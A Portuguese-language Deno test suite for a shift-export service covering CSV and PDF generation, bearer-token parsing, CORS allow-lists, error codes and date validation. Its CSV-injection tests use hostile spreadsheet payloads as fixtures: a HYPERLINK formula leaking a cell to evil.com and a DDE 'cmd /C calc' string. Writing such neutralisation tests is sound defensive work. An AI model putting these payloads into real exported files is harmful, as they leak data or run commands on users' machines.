    assertEquals(res.headers.get("Content-Type"), "application/json");
    assertEquals(res.headers.get("Cache-Control"), "no-store");
    const corpo = await res.json();
    assertEquals(corpo, {
      code: "erro_interno",
      message: "erro_interno",
      details: null,
      hint: null,
    });

    // Espião de logs: apenas a constante sanitizada é logada,
    // sem segundo argumento e sem vazar a mensagem de erro bruta ou detalhes internos (RN15)
    assertEquals(logsError.length, 1);
    assertEquals(logsError[0], ["exportar-turnos: erro interno ao gerar pdf"]);
  } finally {
    console.error = originalConsoleError;
  }
});

Deno.test("exportar-turnos: gerarCsv e handler CSV suportam e preservam emojis e unicode UTF-8 perfeitamente", async () => {
  const turnosComEmoji: TurnoExportacao[] = [
    {
      turno_id: "f2000000-0000-4000-8000-000000000305",
      data: "2026-09-22",
      funcao: "Pizzaiolo 🍕",
      inicio_em: "2026-09-22T17:00:00Z",
      fim_em: "2026-09-23T01:00:00Z",
      checkin_em: "2026-09-22T17:02:00Z",
      checkout_em: "2026-09-23T01:00:00Z",
      valor_acordado_centavos: 17500,
      contraparte: "Cantina & Pizzaria 🍷",
      verificacao: "verificado",
    },
  ];

  // 1. gerarCsv preserva os emojis no texto CSV
  const csv = gerarCsv(turnosComEmoji);
  assertStringIncludes(csv, "Pizzaiolo 🍕");
  assertStringIncludes(csv, "Cantina & Pizzaria 🍷");

  // 2. handler devolve 200 com text/csv; charset=utf-8
  const e = criarEspiao(turnosComEmoji);
  const res = await chamar(
    e,
    requisicao({
      de: "2026-09-01T00:00:00Z",
      ate: "2026-09-30T23:59:59Z",
      formato: "csv",
    }),
  );

  assertEquals(res.status, 200);
  assertEquals(res.headers.get("Content-Type"), "text/csv; charset=utf-8");
  const corpo = await res.text();
  assertStringIncludes(corpo, "Pizzaiolo 🍕");
  assertStringIncludes(corpo, "Cantina & Pizzaria 🍷");
});

Deno.test("porta: validacao estrita do formato Authorization Bearer rejeita malformados e aceita case-insensitive", async () => {
  const esquemasInvalidos = [
    "Basic dXNlcjpwYXNz",
    "Token token-valido",
    "Digest username=abc",
    "Bearer",
    "Bearer ",
    "X Bearer token-valido",
    "Bearer token-valido extra",
    "Bearertoken-valido",
  ];

  for (const auth of esquemasInvalidos) {
    const e = criarEspiao();
    const req = new Request(`${URL_BASE}/functions/v1/exportar-turnos`, {
      method: "POST",
      headers: {
        Authorization: auth,
        "Content-Type": "application/json",
      },
      body: JSON.stringify({ formato: "csv" }),
    });
    const res = await chamar(e, req);

    assertEquals(res.status, 401, `Esquema '${auth}' deveria ser recusado com 401`);
    assertEquals((await res.json()).code, "nao_autenticado");
    assertEquals(e.pedidos.length, 0, `Esquema '${auth}' não deve acessar o banco`);
    assertEquals(e.chamadasAuth.length, 0, `Esquema '${auth}' não deve chamar Auth`);
  }

  // Caso positivo com flag case-insensitive ("bearer token-valido")
  const ePositivo = criarEspiao();
  const reqPositivo = new Request(`${URL_BASE}/functions/v1/exportar-turnos`, {
    method: "POST",
    headers: {
      Authorization: "bearer token-valido",
      "Content-Type": "application/json",
    },
    body: JSON.stringify({ formato: "csv" }),
  });
  const resPositivo = await chamar(ePositivo, reqPositivo);
  assertEquals(resPositivo.status, 200, "bearer em minúsculo deve ser aceito na porta pela flag /i");
  assertEquals(ePositivo.chamadasAuth.length, 1);
});

// ── Segurança: Neutralização de Fórmulas CSV (OWASP CSV Injection / CWE-1236) ──

Deno.test("seguranca csv: gerarCsv neutraliza formulas (=, +, -, @, TAB, \\r) em colunas de texto livre com prefixo ' e aspas em \\r", () => {
  const turnosInjecao: TurnoExportacao[] = [
    {
      turno_id: "f3000000-0000-4000-8000-000000000001",
      data: "2026-09-22",
      funcao: '=HYPERLINK("http://evil.com?leak="&A1; "Clique aqui")',
      inicio_em: "2026-09-22T18:00:00Z",
      fim_em: "2026-09-23T02:00:00Z",
      checkin_em: null,
      checkout_em: null,
      valor_acordado_centavos: 15000,
      contraparte: "@SUM(1+1)*cmd|' /C calc'!A0",
      verificacao: "verificado",
    },
    {
      turno_id: "f3000000-0000-4000-8000-000000000002",
      data: "2026-09-23",
      funcao: "+1+1",
      inicio_em: "2026-09-23T18:00:00Z",
      fim_em: "2026-09-24T02:00:00Z",
      checkin_em: null,
      checkout_em: null,
      valor_acordado_centavos: 15000,
      contraparte: "-1+1",
      verificacao: "pendente",
    },
    {
      turno_id: "f3000000-0000-4000-8000-000000000003",
      data: "2026-09-24",
      funcao: "\tDDE_EXEC",
      inicio_em: "2026-09-24T18:00:00Z",
      fim_em: "2026-09-25T02:00:00Z",
      checkin_em: null,
      checkout_em: null,
      valor_acordado_centavos: 15000,
      contraparte: "\rCR_INJECTION",
      verificacao: "nao_verificado",
    },
  ];

  const csv = gerarCsv(turnosInjecao);

  // Prova que = foi neutralizado com ' e escapado com aspas duplas internas
  assertStringIncludes(csv, `"'=HYPERLINK(""http://evil.com?leak=""&A1; ""Clique aqui"")"`);

  // Prova que @ foi neutralizado com '
  assertStringIncludes(csv, `'@SUM(1+1)*cmd|' /C calc'!A0`);

  // Prova que + foi neutralizado com '
  assertStringIncludes(csv, `'+1+1`);

  // Prova que - foi neutralizado com '
  assertStringIncludes(csv, `'-1+1`);

  // Prova que TAB (\t) foi neutralizado com '
  assertStringIncludes(csv, `'\tDDE_EXEC`);

  // Prova que \r foi neutralizado com ' e envolvido por aspas duplas (RFC 4180)
  assertStringIncludes(csv, `"'\rCR_INJECTION"`);
});

Deno.test("seguranca csv: escaparCelulaCsv envolve células com \\r em aspas duplas e preserva RFC 4180", () => {
  assertEquals(escaparCelulaCsv("linha1\rlinha2"), '"linha1\rlinha2"');
  assertEquals(escaparCelulaCsv("linha1\nlinha2"), '"linha1\nlinha2"');
  assertEquals(escaparCelulaCsv('texto com "aspas"'), '"texto com ""aspas"""');
  assertEquals(escaparCelulaCsv("texto,com,virgula"), '"texto,com,virgula"');
  assertEquals(escaparCelulaCsv("texto normal"), "texto normal");
});

Deno.test("seguranca csv: textos legítimos (hífen no meio, etc.) NÃO são alterados de forma que quebre", () => {
  const turnosLegitimos: TurnoExportacao[] = [
    {
      turno_id: "f3000000-0000-4000-8000-000000000004",
      data: "2026-09-22",
      funcao: "Auxiliar de Cozinha",
      inicio_em: "2026-09-22T18:00:00Z",
      fim_em: "2026-09-23T02:00:00Z",
      checkin_em: null,
      checkout_em: null,
      valor_acordado_centavos: 15000,
      contraparte: "Maria-José Bar e Restaurante",
      verificacao: "verificado",
    },
  ];

  const csv = gerarCsv(turnosLegitimos);

  // Nome legítimo com hífen no meio NÃO recebe apóstrofo
  assertStringIncludes(csv, "Maria-José Bar e Restaurante");
  assert(!csv.includes("'Maria-José"), "Hífen no meio não deve disparar prefixação de apóstrofo");

  // Coluna de checkin ausente formatada com "-" NÃO deve virar "'-'"
  assertStringIncludes(csv, ",-,");
  assert(!csv.includes("'-'"), "Marcador '-' do sistema não deve ser alterado");
});

Deno.test("seguranca csv (0g): neutralizarFormulaCsv e escaparCelulaCsv cobrem =HYPERLINK(...), +1, -1+1, @SUM e valor normal intacto", () => {
  // 1. =HYPERLINK(...)
  const hyperlinkFormula = '=HYPERLINK("http://evil.com", "clique")';
  assertEquals(neutralizarFormulaCsv(hyperlinkFormula), `'=HYPERLINK("http://evil.com", "clique")`);
  assertEquals(escaparCelulaCsv(hyperlinkFormula), `"'=HYPERLINK(""http://evil.com"", ""clique"")"`);

  // 2. +1
  assertEquals(neutralizarFormulaCsv("+1"), "'+1");
  assertEquals(escaparCelulaCsv("+1"), "'+1");

  // 3. -1+1
  assertEquals(neutralizarFormulaCsv("-1+1"), "'-1+1");
  assertEquals(escaparCelulaCsv("-1+1"), "'-1+1");

  // 4. @SUM
  assertEquals(neutralizarFormulaCsv("@SUM"), "'@SUM");
  assertEquals(escaparCelulaCsv("@SUM"), "'@SUM");
  assertEquals(neutralizarFormulaCsv("@SUM(1+1)"), "'@SUM(1+1)");
  assertEquals(escaparCelulaCsv("@SUM(1+1)"), "'@SUM(1+1)");

  // 5. Valores normais intactos
  assertEquals(neutralizarFormulaCsv("Garçom"), "Garçom");
  assertEquals(escaparCelulaCsv("Garçom"), "Garçom");

  assertEquals(neutralizarFormulaCsv("Bar do Zé"), "Bar do Zé");
  assertEquals(escaparCelulaCsv("Bar do Zé"), "Bar do Zé");

  assertEquals(neutralizarFormulaCsv("-"), "-");
  assertEquals(escaparCelulaCsv("-"), "-");

  assertEquals(neutralizarFormulaCsv("123"), "123");
  assertEquals(escaparCelulaCsv("123"), "123");

  // Valor normal com vírgula (RFC 4180) intacto sem apóstrofo indevido
  assertEquals(neutralizarFormulaCsv("R$ 150,00"), "R$ 150,00");
  assertEquals(escaparCelulaCsv("R$ 150,00"), '"R$ 150,00"');
});

Deno.test("seguranca csv: CSV inicia com BOM UTF-8 (\\uFEFF) para compatibilidade com acentos no Excel", () => {
  const csv = gerarCsv(TURNOS_MOCK);
  assert(csv.startsWith("\uFEFF"), "CSV deve iniciar com BOM UTF-8 (\\uFEFF)");
});

const ORIGEM_PERMITIDA = "https://painel.exemplo.test";
const ORIGEM_FORA = "https://site-malicioso.com";

function chamarComCors(e: Espiao, req: Request, origensCors: string): Promise<Response> {
  return handler(req, {
    fetchFn: e.fetchFn,
    sqlClient: e.sql,
    supabaseUrl: URL_BASE,
    anonKey: ANON,
    origensCors,
  });
}

function requisicaoComOrigem(origem: string, metodo = "POST"): Request {
  const req = requisicao(undefined, "token-valido", metodo);
  const headers = new Headers(req.headers);
  headers.set("Origin", origem);
  return new Request(req, { headers });
}

Deno.test("seguranca CORS / lista vazia: requisicao OPTIONS recebe 405 metodo_nao_permitido e nao expoe Access-Control-Allow-Origin", async () => {
  const e = criarEspiao();
  const req = new Request(`${URL_BASE}/functions/v1/exportar-turnos`, {
    method: "OPTIONS",
    headers: { Origin: ORIGEM_FORA },
  });
  const res = await chamarComCors(e, req, "");

  assertEquals(res.status, 405);
  const corpo = await res.json();
  assertEquals(corpo.code, "metodo_nao_permitido");
  assertEquals(res.headers.get("Access-Control-Allow-Origin"), null, "nao deve refletir nem conceder CORS curinga");
  assertEquals(res.headers.get("Vary"), null, "lista vazia preserva o comportamento anterior");
  assertEquals(e.pedidos, [], "OPTIONS nao deve tocar no banco");
  assertEquals(e.chamadasAuth, [], "OPTIONS nao deve chamar Auth");
});

Deno.test("cors exportar-turnos: preflight de origem na lista devolve 204 com ACAO igual a origem, Vary e sem tocar em Auth nem banco", async () => {
  const e = criarEspiao();
  const res = await chamarComCors(e, requisicaoComOrigem(ORIGEM_PERMITIDA, "OPTIONS"), ORIGEM_PERMITIDA);

  assertEquals(res.status, 204);
  assertEquals(res.headers.get("Access-Control-Allow-Origin"), ORIGEM_PERMITIDA);
  assertEquals(res.headers.get("Access-Control-Allow-Methods"), "POST, OPTIONS");
  assertEquals(res.headers.get("Access-Control-Allow-Headers"), "authorization, content-type, apikey, x-client-info");
  assertEquals(res.headers.get("Vary"), "Origin");
  assertEquals(res.headers.get("Access-Control-Allow-Credentials"), null);
  assertEquals(e.pedidos, [], "preflight nao deve tocar no banco");
  assertEquals(e.chamadasAuth, [], "preflight nao deve chamar Auth");
});

Deno.test("cors exportar-turnos: preflight de origem fora da lista nao recebe ACAO", async () => {
  const e = criarEspiao();
  const res = await chamarComCors(e, requisicaoComOrigem(ORIGEM_FORA, "OPTIONS"), ORIGEM_PERMITIDA);

  assertEquals(res.status, 405);
  assertEquals((await res.json()).code, "metodo_nao_permitido");
  assertEquals(res.headers.get("Access-Control-Allow-Origin"), null);
  assertEquals(res.headers.get("Vary"), "Origin");
  assertEquals(e.chamadasAuth, []);
});

Deno.test("cors exportar-turnos: POST real do CSV de origem na lista leva ACAO e Vary, e mantem no-store", async () => {
  const e = criarEspiao();
  const res = await chamarComCors(e, requisicaoComOrigem(ORIGEM_PERMITIDA), ORIGEM_PERMITIDA);

  assertEquals(res.status, 200);
  assertEquals(res.headers.get("Content-Type"), "text/csv; charset=utf-8");
  assertEquals(res.headers.get("Cache-Control"), "no-store");
  assertEquals(res.headers.get("Access-Control-Allow-Origin"), ORIGEM_PERMITIDA);
  assertEquals(res.headers.get("Vary"), "Origin");
  assert((await res.text()).length > 0);
});

Deno.test("cors exportar-turnos: POST real de origem fora da lista nao leva ACAO", async () => {
  const e = criarEspiao();
  const res = await chamarComCors(e, requisicaoComOrigem(ORIGEM_FORA), ORIGEM_PERMITIDA);

  assertEquals(res.status, 200);
  assertEquals(res.headers.get("Access-Control-Allow-Origin"), null);
  assertEquals(res.headers.get("Vary"), "Origin");
});

Deno.test("cors exportar-turnos: 401 e 204 sem turnos de origem na lista tambem levam ACAO", async () => {
  const e401 = criarEspiao(TURNOS_MOCK, false);
  const r401 = await chamarComCors(e401, requisicaoComOrigem(ORIGEM_PERMITIDA), ORIGEM_PERMITIDA);
  assertEquals(r401.status, 401);
  assertEquals(r401.headers.get("Access-Control-Allow-Origin"), ORIGEM_PERMITIDA);

  const eVazio = criarEspiao([]);
  const r204 = await chamarComCors(eVazio, requisicaoComOrigem(ORIGEM_PERMITIDA), ORIGEM_PERMITIDA);
  assertEquals(r204.status, 204);
  assertEquals(r204.headers.get("Access-Control-Allow-Origin"), ORIGEM_PERMITIDA);
});

Deno.test("cors exportar-turnos: asterisco na configuracao nao vira curinga", async () => {
  const e = criarEspiao();
  const original = console.warn;
  console.warn = () => {};
  try {
    const res = await chamarComCors(e, requisicaoComOrigem(ORIGEM_FORA), "*");
    assertEquals(res.headers.get("Access-Control-Allow-Origin"), null);
    const pre = await chamarComCors(e, requisicaoComOrigem(ORIGEM_FORA, "OPTIONS"), "*");
    assertEquals(pre.status, 405);
    assertEquals(pre.headers.get("Access-Control-Allow-Origin"), null);
  } finally {
    console.warn = original;
  }
});

Deno.test("exportar-turnos: falha interna em gerarPdfFn retorna 500 erro_interno", async () => {
  const e = criarEspiao(TURNOS_MOCK);
  const req = requisicao({ formato: "pdf" });
  const res = await handler(req, {
    fetchFn: e.fetchFn,
    sqlClient: e.sql,
    supabaseUrl: URL_BASE,
    anonKey: ANON,
    gerarPdfFn: () => Promise.reject(new Error("Falha interna de renderizacao PDF")),
  });
  assertEquals(res.status, 500);
  const json = await res.json();
  assertEquals(json.code, "erro_interno");
});

Deno.test("exportar-turnos: usuario com id nao-string no Auth retorna 401 nao_autenticado", async () => {
  const e = criarEspiao(TURNOS_MOCK, true, 12345);
  const req = requisicao({ formato: "csv" });
  const res = await chamar(e, req);
  assertEquals(res.status, 401);
  const json = await res.json();
  assertEquals(json.code, "nao_autenticado");
});

// Auth fora do ar não é token inválido: 401 desloga a pessoa (o app trata 401 como sessão perdida), e 502 pede só para tentar de novo.
Deno.test("exportar-turnos: Auth com 5xx retorna 502 erro_interno, e nao 401, sem consultar o banco", async () => {
  for (const status of [500, 502, 503, 504]) {
    const e = criarEspiao();
    e.fetchFn = () => Promise.resolve(new Response(JSON.stringify({ message: "error" }), { status }));
    const res = await chamar(e, requisicao());
    assertEquals(res.status, 502, `Auth ${status}`);
    assertEquals((await res.json()).code, "erro_interno", `Auth ${status}`);
    assertEquals(e.pedidos.length, 0, `Auth ${status}`);
  }
});

Deno.test("exportar-turnos: falha de rede ao chamar o Auth retorna 502 erro_interno, e nao 401", async () => {
  const e = criarEspiao();
  e.fetchFn = () => Promise.reject(new TypeError("error sending request"));
  const original = console.error;
  console.error = () => {};
  try {
    const res = await chamar(e, requisicao());
    assertEquals(res.status, 502);
    assertEquals((await res.json()).code, "erro_interno");
    assertEquals(e.pedidos.length, 0);
  } finally {
    console.error = original;
  }
});

Deno.test("exportar-turnos: o Auth recusando o token (4xx) segue retornando 401 nao_autenticado", async () => {
  for (const status of [400, 401, 403]) {
    const e = criarEspiao();
    e.fetchFn = () => Promise.resolve(new Response(JSON.stringify({ message: "invalid" }), { status }));
    const res = await chamar(e, requisicao());
    assertEquals(res.status, 401, `Auth ${status}`);
    assertEquals((await res.json()).code, "nao_autenticado", `Auth ${status}`);
    assertEquals(e.pedidos.length, 0, `Auth ${status}`);
  }
});

Deno.test("exportar-turnos: corpo com JSON quebrado ou nao-objeto retorna 422 campo_obrigatorio formato", async () => {
  const e = criarEspiao();
  const reqQuebrado = new Request(`${URL_BASE}/functions/v1/exportar-turnos`, {
    method: "POST",
    headers: {
      Authorization: "Bearer token-valido",
      "Content-Type": "application/json",
    },
    body: "{ invalido",
  });
  const resQuebrado = await chamar(e, reqQuebrado);
  assertEquals(resQuebrado.status, 422);
  assertEquals((await resQuebrado.json()).code, "campo_obrigatorio");

  const reqNaoObj = new Request(`${URL_BASE}/functions/v1/exportar-turnos`, {
    method: "POST",
    headers: {
      Authorization: "Bearer token-valido",
      "Content-Type": "application/json",
    },
    body: JSON.stringify("string-nao-objeto"),
  });
  const resNaoObj = await chamar(e, reqNaoObj);
  assertEquals(resNaoObj.status, 422);
  assertEquals((await resNaoObj.json()).code, "campo_obrigatorio");
});

Deno.test("exportar-turnos: metodos PUT e OPTIONS retornam 405 metodo_nao_permitido", async () => {
  const e = criarEspiao();
  for (const method of ["PUT", "OPTIONS"]) {
    const req = requisicao({}, "token-valido", method);
    const res = await chamar(e, req);
    assertEquals(res.status, 405);
    assertEquals((await res.json()).code, "metodo_nao_permitido");
  }
});






// byVNbblH: `de` e `ate` são instantes ISO-8601 com fuso (contrato `Instante`, `format: date-time`); o resto é `422 campo_invalido`.
Deno.test("recusa 'de' e 'ate' que não são instante ISO-8601 com 422 campo_invalido (details do campo)", async () => {
  const invalidos = ["Nov 1, 2026", "2026-11-01", "1", "2026-11-01T10:00:00", "2026-11-01 10:00:00Z", "2026-02-30T00:00:00Z", "2026-13-01T00:00:00Z", "2026-09-01T25:00:00Z", "2026-09-01T10:61:00Z", "2026-09-01T10:00:61Z", ""];
  for (const campo of ["de", "ate"] as const) {
    for (const valor of invalidos) {
      if (valor === "") continue; // vazio equivale a omitido (default dos 15 dias), regra anterior
      const e = criarEspiao();
      const corpo: Record<string, unknown> = { de: "2026-09-01T00:00:00Z", ate: "2026-09-10T00:00:00Z", formato: "csv" };
      corpo[campo] = valor;
      const res = await chamar(e, requisicao(corpo));
      assertEquals(res.status, 422, `${campo}=${valor}`);
      const json = await res.json();
      assertEquals(json.code, "campo_invalido", `${campo}=${valor}`);
      assertEquals(json.details, campo, `${campo}=${valor}`);
      assertEquals(e.pedidos.length, 0, `${campo}=${valor}: nada consultado`);
    }
  }
});

Deno.test("recusa 'de' e 'ate' que não são texto (número, objeto) com 422 campo_invalido", async () => {
  for (const campo of ["de", "ate"] as const) {
    for (const valor of [1, 1790000000000, {}, ["2026-09-01T00:00:00Z"], true]) {
      const e = criarEspiao();
      const corpo: Record<string, unknown> = { de: "2026-09-01T00:00:00Z", ate: "2026-09-10T00:00:00Z", formato: "csv" };
      corpo[campo] = valor;
      const res = await chamar(e, requisicao(corpo));
      assertEquals(res.status, 422, `${campo}=${JSON.stringify(valor)}`);
      assertEquals((await res.json()).details, campo);
    }
  }
});

Deno.test("aceita 'de' e 'ate' ISO-8601 com Z, com milissegundos (o que o iOS manda) e com deslocamento", async () => {
  for (
    const [de, ate] of [
      ["2026-09-01T00:00:00Z", "2026-09-10T00:00:00Z"],
      ["2026-09-01T03:00:00.000Z", "2026-10-01T02:59:59.999Z"],
      ["2026-09-01T00:00:00-03:00", "2026-09-10T00:00:00+00:00"],
      ["2026-09-01t00:00:00z", "2026-09-10T00:00:00.5+05:30"],
    ]
  ) {
    const e = criarEspiao();
    const res = await chamar(e, requisicao({ de, ate, formato: "csv" }));
    assertEquals(res.status, 200, `${de} .. ${ate}`);
    assertEquals(e.pedidos.length, 1);
    assertEquals(e.pedidos[0].de, de);
    assertEquals(e.pedidos[0].ate, ate);
  }
});

// Um turno de cada situação. O cancelado nunca tem presença verificada: no banco ele fica como `nao_verificado`.
const SITUACOES: TurnoExportacao[] = [
  { ...TURNOS_MOCK[0], verificacao: "verificado", cancelado: false },
  { ...TURNOS_MOCK[0], verificacao: "nao_verificado", cancelado: false },
  { ...TURNOS_MOCK[0], verificacao: "nao_verificado", cancelado: true },
  { ...TURNOS_MOCK[0], verificacao: "pendente", cancelado: true },
  { ...TURNOS_MOCK[0], verificacao: "pendente", cancelado: false },
];
const ESPERADAS = ["Verificado", "Não verificado", "Cancelado", "Cancelado", "Pendente"];

Deno.test("CSV: o turno cancelado sai como cancelado, e os acentos chegam à planilha", () => {
  const csv = gerarCsv(SITUACOES);
  assert(csv.startsWith(BOM_UTF8), "sem a marca, a planilha troca as letras acentuadas");
  assertEquals(csv.split("\r\n").slice(1).map((linha) => linha.split(",").at(-1)), ESPERADAS);
  assertEquals(new TextDecoder("utf-8", { ignoreBOM: true }).decode(new TextEncoder().encode(csv)), csv);
  assert(!/Funcao|Inicio|Nao verificado/.test(csv));
});

/** Tudo o que o PDF desenha como texto. */
async function textosDoPdf(turnos: TurnoExportacao[]): Promise<string[]> {
  const textos: string[] = [];
  const original = PDFPage.prototype.drawText;
  PDFPage.prototype.drawText = function (texto, opcoes) {
    textos.push(texto);
    return original.call(this, texto, opcoes);
  };
  try {
    await gerarPdf(turnos, "2026-09-01T00:00:00Z", "2026-09-30T23:59:59Z");
  } finally {
    PDFPage.prototype.drawText = original;
  }
  return textos;
}

Deno.test("PDF: o turno cancelado sai como cancelado, e nada sai sem acento", async () => {
  const textos = await textosDoPdf(SITUACOES);
  assertEquals(textos.filter((texto) => ESPERADAS.includes(texto)), ESPERADAS);
  for (const esperado of ["Frila - Relatório Consolidado de Turnos", "Função", "Início", "Check-in", "Check-out"]) assert(textos.includes(esperado), esperado);
  assert(textos.some((texto) => texto.startsWith("Período: ")));
  assert(textos.includes("O valor exibido é o acordado e registrado entre as partes, nunca um pagamento processado pelo Frila."));
  assert(!textos.some((texto) => texto.includes("RN09")), "código interno não vai para quem usa");
  assert(!textos.some((texto) => /Relatorio|Periodo|Funcao|Inicio|Nao verificado|exibido e o/.test(texto)));
});

Deno.test("PDF: o turno cancelado fica fora do valor, e a linha diz quantos", async () => {
  const turno = (cancelado: boolean): TurnoExportacao => ({ ...TURNOS_MOCK[0], valor_acordado_centavos: 18000, cancelado });
  const total = async (cancelados: boolean[]) =>
    (await textosDoPdf(cancelados.map(turno))).find((texto) => texto.startsWith("Total: "));
  assertEquals(await total([false, false, true, true, false]), "Total: 5 turnos | Valor acordado: R$ 540,00 | 2 cancelados, fora do valor");
  assertEquals(await total([true]), "Total: 1 turno | Valor acordado: R$ 0,00 | 1 cancelado, fora do valor");
  assertEquals(await total([false, false]), "Total: 2 turno(s) | Valor total acordado: R$ 360,00");
});
